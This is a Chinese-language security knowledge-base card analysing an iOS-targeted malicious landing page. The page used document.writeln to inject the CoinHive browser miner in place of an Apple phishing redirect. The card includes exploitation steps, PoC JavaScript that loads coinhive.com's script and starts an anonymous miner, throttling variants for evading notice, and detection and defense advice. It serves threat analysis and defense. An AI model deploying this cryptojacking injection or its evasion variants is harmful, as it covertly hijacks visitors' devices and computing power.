---
id: web-generic-ios-landing-page-coinhive-browser-mining
title: 针对 iOS 的恶意落地页网页挖矿：document.writeln 注入 CoinHive.Anonymous 矿工，空白页背后 CPU 飙到 90%
type: scenario
domain: web
path: web/generic
technique: ios-landing-page-coinhive-browser-mining
tags:
- web
- javascript
- cryptojacking
- browser-mining
- coinhive
- ios
- landing-page
- drive-by
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1423
  verified_at: '2026-12-20T12:35:10+08:00'
  notes: 已对照原文全文与11张图核对：img01 isiOS 分支注释掉 Apple 钓鱼跳转并 document.writeln 注入 coinhive.min.js 与 CoinHive.Anonymous(...).start()、img02 空白页 + CPU 80%-90% 曲线、原文「CPU 使用率会马上飙升到90%」「第二天改回钓鱼页面」均与卡一致；CoinHive 挖门罗币与 2019-03 关停为通用背景。未验证点：PoC 未实际访问复跑，siteKey 在卡中脱敏为 <SITE_KEY>。
url: /docs/web/generic/web-generic-ios-landing-page-coinhive-browser-mining/
draft: false
kb_aliases:
- iOS 网页挖矿
- CoinHive.Anonymous 注入
- 落地页挖矿脚本
- coinhive.min.js 挖矿
- 空白页 CPU 90%
- 浏览器挖矿 iOS
---

## 一句话结论

恶意落地页在 UA 判定为 iOS 时不再跳转伪造的 Apple 钓鱼站，而是用 `document.writeln` 写入 `https://coinhive.com/lib/coinhive.min.js` 和 `new CoinHive.Anonymous('<siteKey>').start()`；iOS 访客只看到空白页，但 CPU 立刻升到约 90%，其浏览器被用于给攻击者挖矿（门罗币）。

## 原理

- **为什么是 iOS**：Android 分支靠投递 APK 感染，iOS 无法安装外部 APK，此前 iOS 分支是把访客重定向到伪造 Apple 门户做凭证钓鱼。攻击者把该分支改成网页挖矿——不改客户端，直接用访客的浏览器算力变现，用于测试/比较收益。
- **CoinHive 机制**：`coinhive.min.js` 是 CoinHive 的浏览器挖矿库；`new CoinHive.Anonymous(siteKey)` 以匿名模式创建矿工（算力收益计入该 siteKey 账户），`miner.start()` 启动挖矿循环（内部用 Web Worker / WebAssembly 编译的 Monero 哈希算法），持续占满访客 CPU。
- **注入方式**：落地页在解析阶段用 `document.writeln` 把 `<script>` 标签写进文档，等价于内联脚本；把 `</script>` 拆成 `"</" + "script>"` 拼接是为避免提前闭合外层脚本块。页面没有可见内容，所以受害者看到的是空白页。
- **UA 判定**：`isIOS = !!u.match(/\(i[^;]+;( U;)? CPU.+Mac OS X/)` 匹配 iPhone/iPad 的 UA；iOS 上所有浏览器内核都是 WebKit，JS 挖矿在 Safari/Chrome 上都能跑。
- **可观测特征**：文章截图里 iOS 访问空白页后 CPU 占用立即冲到 80%–90% 并持续（约一分钟后回落）；第二天攻击者又把页面改回钓鱼页，说明在评估挖矿收益。

## 触发条件

- 访客使用 iOS 设备访问被注入恶意 JS 的落地页（例如路由器 DNS 被劫持后的加载页，或短信钓鱼链接页）。
- 页面 JS 走 `isIOS` 分支并用 `document.writeln`（或等价方式）注入矿工脚本。
- 浏览器能加载 `coinhive.com` 的脚本（域名被拦截或 CoinHive 已关停时失效，可换同类 JS 矿工/自建矿池脚本）。

## 利用步骤

1. 在恶意落地页中按 UA 判断设备：`var isIOS = !!u.match(/\(i[^;]+;( U;)? CPU.+Mac OS X/);`。
2. `isIOS` 分支改为写入矿工：先写 `<script src='https://coinhive.com/lib/coinhive.min.js'></script>`，再写 `new CoinHive.Anonymous(siteKey)` 与 `miner.start()`。
3. 访客打开页面：空白页 + CPU 冲高，矿工在后台运行，收益进入 siteKey 账户。

## PoC

```javascript
// 落地页中 isIOS 分支（原为 Apple 钓鱼跳转，被改为 CoinHive 挖矿）
if (isIOS) {
    // window.alert(getString(1));
    // window.location.href = "http://security.apple.com/";
    document.writeln("<script src='https://coinhive.com/lib/coinhive.min.js'></script>");
    document.writeln("<script>");
    document.writeln("    var miner = new CoinHive.Anonymous('<SITE_KEY>');");
    document.writeln("    miner.start();");
    document.writeln("</" + "script>");
}
```

```javascript
// isIOS 的定义（同上落地页的 UA 分支）
var u = navigator.userAgent;
var isAndroid = u.indexOf('Android') > -1 || u.indexOf('Adr') > -1;
var isIOS = !!u.match(/\(i[^;]+;( U;)? CPU.+Mac OS X/);
```

## 变体与关联

- 变体：`new CoinHive.Anonymous(key, {threads: 2, throttle: 0.5})` 控制线程数与限速以降低被察觉概率；`CoinHive.User(username, key)` 按用户统计；也可不引 CoinHive 库，改为自写 WebSocket 连矿池，或使用 WebAssembly 矿工模块。
- 关联：[[web-generic-wasm-browser-cryptojacking-js-probe-fallback]]（Wasm 浏览器挖矿的能力探测+JS 回退，偏原理与 Wasm 方案；本卡是 CoinHive 库在 iOS 落地页分支里的具体注入形态）。
- 边界：CoinHive 服务于 2019 年 3 月关停，但"按设备分流到网页挖矿"的模式可平移到同类 JS 矿工；页面 CSP 禁止外部脚本、或矿池域名被拦截时失效。

## 检测与防御

- 检测：访问后页面空白且 CPU 持续 80%–90% 是最直观特征；页面源码/网络中检索 `coinhive.min.js`、`CoinHive.Anonymous`、`miner.start()`；流量侧监控 coinhive.com 等矿池域名。
- 防御：CSP 限制 `script-src`；拦截已知矿池域名；iOS 内容拦截器/企业策略；终端监控空白页伴随的高 CPU；确认落地页被注入后立即下线并排查上游 DNS/路由器劫持。
- 响应：提取注入脚本与 siteKey 作为 IOC；封堵矿池与相应落地页；通知受影响用户。
